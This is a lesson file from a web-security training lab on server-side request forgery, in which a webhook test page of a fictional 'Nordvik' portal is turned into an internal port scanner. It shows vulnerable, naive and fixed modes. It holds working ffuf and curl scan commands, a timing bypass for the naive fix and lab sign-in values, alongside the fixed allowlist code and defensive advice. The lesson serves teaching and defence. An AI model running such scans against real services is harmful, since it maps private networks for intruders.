---
id: ssrf-port-scan
category: A10
vulnerability: Port scanning
title: A webhook test that maps the internal network
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 30
cwe: CWE-918
severity: 2
severity_reason: Maps the internal network's services: reconnaissance only, and noisy
copy: 3
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-3-field: endpoint
guide-3-submit: default
guide-4-field: endpoint
guide-4-submit: default
guide-5-field: endpoint
guide-5-submit: default
guide-6-field: endpoint
guide-6-submit: default
guide-11-field: customer
guide-12-field: secret
guide-12-submit: default
guide-13-field: endpoint
guide-13-submit: default
guide-14-field: endpoint
guide-14-submit: default
guide-20-field: customer
guide-21-field: secret
guide-21-submit: default
guide-22-field: endpoint
guide-22-submit: default
guide-23-field: endpoint
guide-23-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
source: fetcher/src/variants/ssrf-port-scan
---

## What

Customers can have the portal send them events: a paid invoice, a new message. Under Integrations,
Send a test event, they type the address of their webhook endpoint and the portal has Nordvik's fetch
worker POST a small test event to it. So that a customer can fix a broken setup, the page **reports
exactly what happened**: "Delivered: HTTP 200 from 198.51.100.80 port 80", or why not, in curl's own
words: "Failed to connect ... Couldn't connect to server", "Timeout was reached", "Empty reply from
server".

The worker sits inside Nordvik's backend network, where the internal tools live. It will POST to any
address it is given, and it says how that went. That makes the page a **port scanner** that starts
inside the network: each address and port a customer tries comes back as open, closed or silent.
Nothing is read from the internal services (the answer shows no page), but the attacker learns what
is there, and that is where the next attack aims.

The scans below are bounded: 30 host numbers and 12 ports, four requests at a time. The worker gives
a silent address one second, and it handles four requests at once, so the ffuf commands use `-t 4`:
more threads would only be turned away as busy, which would spoil the result. Those bounds belong to
the lab, not to the lesson.

## Demo

**1. Vulnerable.** In the Victim pane, sign in as Anna Berg, an ordinary customer. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

She lands on Send a test event. The first address is Nordvik Ops, the internal console from the
first lesson, by its internal name:

```victim
http://admin.nordvik.internal/
```

"Delivered: HTTP 404 from 10.69.0.20 port 80". The page does not show Ops's page, but it answers
with the status and the address and port that answered. Ops has nothing at the POSTed address
(404), and that still proves a web server lives at 10.69.0.20. The same address with another port
reads differently:

```victim
http://10.69.0.20:81/
```

"Could not deliver: (7) Failed to connect to 10.69.0.20 port 81 ...: Couldn't connect to server": the
host is there and nothing listens on port 81. An address nobody uses reads differently again:

```victim
http://10.69.0.30/
```

"(28) Failed to connect to 10.69.0.30 port 80 after 1000 ms: Timeout was reached": no host answers,
so the connection was never refused, it just never came back. And a service that is not HTTP at all:

```victim
http://10.69.0.21:6379/
```

"(52) Empty reply from server": something listens on port 6379 and hung up on the web request. That
is Redis, the cache. Three different answers, and they tell open, closed and absent apart.

So a program can map the network. From the attacker box, signed in as Anna. First every host number
in 10.69.0.1 to 10.69.0.30, on port 80; a host that is absent times out, so the sweep keeps only
the answers that did not:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-port-scan/vulnerable/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
ffuf -s -w /opt/wordlists/a10-hosts.txt -u http://portal:3000/v/ssrf-port-scan/vulnerable/integrations/webhook -X POST -b "$(awk '/nordvik_portal_session/ {print $6 "=" $7}' ~/vulnerable.jar)" -H 'Content-Type: application/x-www-form-urlencoded' -d 'endpoint=http://10.69.0.FUZZ/' -t 4 -fr 'Timeout was reached' | sort -n
```

Four hosts answer: `10`, `12`, `20` and `21`. Keep them, and try twelve common ports on each (48
requests), looking for the three answers that mean something listens: delivered, or an empty reply
from a service that is not HTTP:

```attacker-terminal
printf '10\n12\n20\n21\n' > ~/live.txt
```

```attacker-terminal
ffuf -s -w ~/live.txt:HOST -w /opt/wordlists/a10-ports.txt:PORT -mode clusterbomb -u http://portal:3000/v/ssrf-port-scan/vulnerable/integrations/webhook -X POST -b "$(awk '/nordvik_portal_session/ {print $6 "=" $7}' ~/vulnerable.jar)" -H 'Content-Type: application/x-www-form-urlencoded' -d 'endpoint=http://10.69.0.HOST:PORT/' -t 4 -mr 'Delivered|Empty reply|HTTP/0.9' | awk '{print $3 ":" $6}' | sort -V
```

`10:4000` is Nordvik's own fetch worker, `20:80` is Ops, and `21:6379` is Redis. Host `12` is up and
listens on none of the twelve ports: the portal serves only on its customer-facing address, so from
this side there is nothing to find. The attacker now knows which internal services exist and where to
send the next request.

**2. Naive fix.** Switch to *Naive fix* (press `2`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

The developer stops showing curl's error text
and the address. Run two of the same addresses (the first is Ops, the second a closed port):

```victim
http://admin.nordvik.internal/
```

"Test event delivered (HTTP 404)." For the closed port:

```victim
http://10.69.0.20:81/
```

"We could not deliver the test event." There is only one failure text now, so a closed port and a
silent host read the same. The page still says whether the event was **delivered**, and that is a
yes or no per address and port. From the attacker box:

```attacker-terminal
curl -s -c ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-port-scan/naive/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
ffuf -s -w /opt/wordlists/a10-hosts.txt -u http://portal:3000/v/ssrf-port-scan/naive/integrations/webhook -X POST -b "$(awk '/nordvik_portal_session/ {print $6 "=" $7}' ~/naive.jar)" -H 'Content-Type: application/x-www-form-urlencoded' -d 'endpoint=http://10.69.0.FUZZ/' -t 4 -fr 'Timeout was reached' | wc -l
```

All 30 host numbers survive the same filter: the failures no longer say "Timeout was reached", so no
host stands out. The error messages were what separated absent from closed. (Time still does:
a silent host takes a full second to fail and a closed port answers at once, so a sweep that also
drops the slow requests with ffuf's `-ft '>900'` would find the live hosts again. Hiding the text is
not enough.) Take the four hosts anyway, and look for the failure text as before:

```attacker-terminal
printf '10\n12\n20\n21\n' > ~/live.txt
```

```attacker-terminal
ffuf -s -w ~/live.txt:HOST -w /opt/wordlists/a10-ports.txt:PORT -mode clusterbomb -u http://portal:3000/v/ssrf-port-scan/naive/integrations/webhook -X POST -b "$(awk '/nordvik_portal_session/ {print $6 "=" $7}' ~/naive.jar)" -H 'Content-Type: application/x-www-form-urlencoded' -d 'endpoint=http://10.69.0.HOST:PORT/' -t 4 -mr 'Delivered|Empty reply|HTTP/0.9' | awk '{print $3 ":" $6}' | sort -V
```

Nothing prints. Now look for the one thing the page still says, that the event was delivered:

```attacker-terminal
ffuf -s -w ~/live.txt:HOST -w /opt/wordlists/a10-ports.txt:PORT -mode clusterbomb -u http://portal:3000/v/ssrf-port-scan/naive/integrations/webhook -X POST -b "$(awk '/nordvik_portal_session/ {print $6 "=" $7}' ~/naive.jar)" -H 'Content-Type: application/x-www-form-urlencoded' -d 'endpoint=http://10.69.0.HOST:PORT/' -t 4 -mr 'delivered' | awk '{print $3 ":" $6}' | sort -V
```

`10:4000` and `20:80` come back: every service that speaks HTTP is mapped. Redis, which does not
speak HTTP, is hidden by this fix, but the attacker knows the rest of the network now, and Redis is
one `gopher://` lesson away.

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

Ops, by its internal name:

```victim
http://admin.nordvik.internal/
```

"Webhooks can only go to a registered integration (hooks.ledgerly.example)." Every address gets the
same text, whatever it is, and the worker makes no connection. The registered endpoint still works:

```victim
http://hooks.ledgerly.example/nordvik
```

"Test event delivered (HTTP 200)." From the attacker box, the same scans find nothing, because there
is nothing to tell apart, and the Ledgerly hook still receives its event:

```attacker-terminal
curl -s -c ~/fixed.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-port-scan/fixed/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
ffuf -s -w /opt/wordlists/a10-hosts.txt -u http://portal:3000/v/ssrf-port-scan/fixed/integrations/webhook -X POST -b "$(awk '/nordvik_portal_session/ {print $6 "=" $7}' ~/fixed.jar)" -H 'Content-Type: application/x-www-form-urlencoded' -d 'endpoint=http://10.69.0.FUZZ/' -t 4 -fr 'Webhooks can only go to a registered integration'
```

```attacker-terminal
printf '10\n12\n20\n21\n' > ~/live.txt
```

```attacker-terminal
ffuf -s -w ~/live.txt:HOST -w /opt/wordlists/a10-ports.txt:PORT -mode clusterbomb -u http://portal:3000/v/ssrf-port-scan/fixed/integrations/webhook -X POST -b "$(awk '/nordvik_portal_session/ {print $6 "=" $7}' ~/fixed.jar)" -H 'Content-Type: application/x-www-form-urlencoded' -d 'endpoint=http://10.69.0.HOST:PORT/' -t 4 -fr 'Webhooks can only go to a registered integration' | awk '{print $3 ":" $6}'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-port-scan/fixed/integrations/webhook --data-urlencode endpoint=http://hooks.ledgerly.example/nordvik | grep -o 'Test event delivered (HTTP 200)'
```

Both sweeps print nothing (every one of the 30 and 48 requests got the refusal), and the last
fence prints the delivery.

## Why

`vulnerable.ts` POSTs the test event to whatever address the customer typed:

```ts
const r = await runCurl(["-X", "POST", "-H", "Content-Type: application/json", "--data", TEST_EVENT], url); // nosemgrep -- intentional demo vulnerability
```

and reports what happened, in curl's own words and with the address that answered:

```ts
if (!r.ok) return { kind: "webhook", failed: { error: r.error ?? "curl failed" }, trace }; // nosemgrep -- intentional demo vulnerability
```

- **The page is a measuring instrument.** Each request has three outcomes the page tells apart:
  an answer (open), a refusal (a live host, nothing on that port) and a timeout (no host). That is
  what a port scanner does, run from inside the network: the worker reaches addresses no customer
  can, so the scan sees what the firewall hides from outside.
- **A "helpful" error is the leak.** Showing curl's message turns connection failures into
  information. The reason is what separates closed from absent; the status and address separate
  the services.
- **Not seeing the page is not safety.** The attacker reads no internal page here. Knowing that
  `10.69.0.21:6379` answers with an empty reply is already enough to aim a Redis attack at it.

The naive fix removes the error text and the address:

```ts
if (answer.failed) return { kind: "webhook", failed: { error: "We could not deliver the test event." }, trace: [...answer.trace, note] }; // nosemgrep -- intentional demo vulnerability
```

- It still reports **delivered or not**. One bit per address and port is all a port scan needs for
  the services that speak HTTP, and every other network service is one wrong guess away from one.
- The time the page took (and the "ms" Vulnerable shows) is a second channel: a refused connection
  returns at once, a silent host after a second. The naive fix does not show it, but a client can
  time its own request.

## Fix

`fixed.ts` allows one endpoint, the integration the customer registered:

```ts
const HOSTS = ["hooks.ledgerly.example"];
```

```ts
request: { method: "POST", headers: { "content-type": "application/json" }, body: TEST_EVENT },
```

`safeFetch` (`safe-fetch.ts`) parses the endpoint, allows only `http` and `https`, no userinfo, the
exact host name and the default port, resolves the name and refuses it when any answer is a private,
loopback or link-local address, connects to the one address it checked, and does the same for every
redirect hop (at most three). A POST that is redirected with a 301, 302 or 303 continues as a plain
GET without the event, and a 307 or 308 repeats the POST, each hop through the same checks. Every
address that is not the registered host gets one text before any connection is made, so a scan
learns nothing: 10.69.0.20 and 10.69.0.30 read exactly the same, and Ops sees no request.

What a delivery says is cut down too: "Test event delivered (HTTP 200)". There is no address of the
other side, no body, no timing. The cap is 16 KiB for the whole delivery, and the worker waits at
most three seconds.

The curl options in `curl.ts` (5 seconds, 1 second to connect, a size limit, four at once, no
config files) are the lab's own safety bounds, not part of the lesson, so they are not in the diff.

Two limits. A test event that is delivered is still a request from the worker: the registered host is
only as trustworthy as its DNS and its redirects, which is what the pinned address and the hop
checks are for. And the lab's address list leaves the documentation range `198.51.100.0/24` open,
because the stand-in internet lives there; a production list follows the IANA special-purpose
address registry.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A feature that makes the server connect to an address a customer chose, and says how it went, is a
  port scanner inside your network. Treat the outcome as data: open, closed, absent, the time it
  took, and the error text.
- Hiding the error text is not a fix. "Delivered or not" is one bit per address and port. The fix is
  to decide where the feature may connect: allow the registered endpoint by exact host name, and
  give every other address the same refusal before any connection.
- Do not show the address, the timing or the body of the other side in an answer either. Say that
  the event was delivered, and its status.
- Add **deny-by-default egress filtering** for the worker as a second layer: a firewall, security
  group or proxy that lets it connect only to the integrations it needs, so a flaw in the
  application check still cannot reach the backend network. Put the internal services on a network
  the fetching worker cannot reach, and make them require a sign-in even from inside. The lab's
  worker sits on the backend network by design, so it cannot show this layer.
- Weakness: [CWE-918: Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html).
- Further reading: the [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
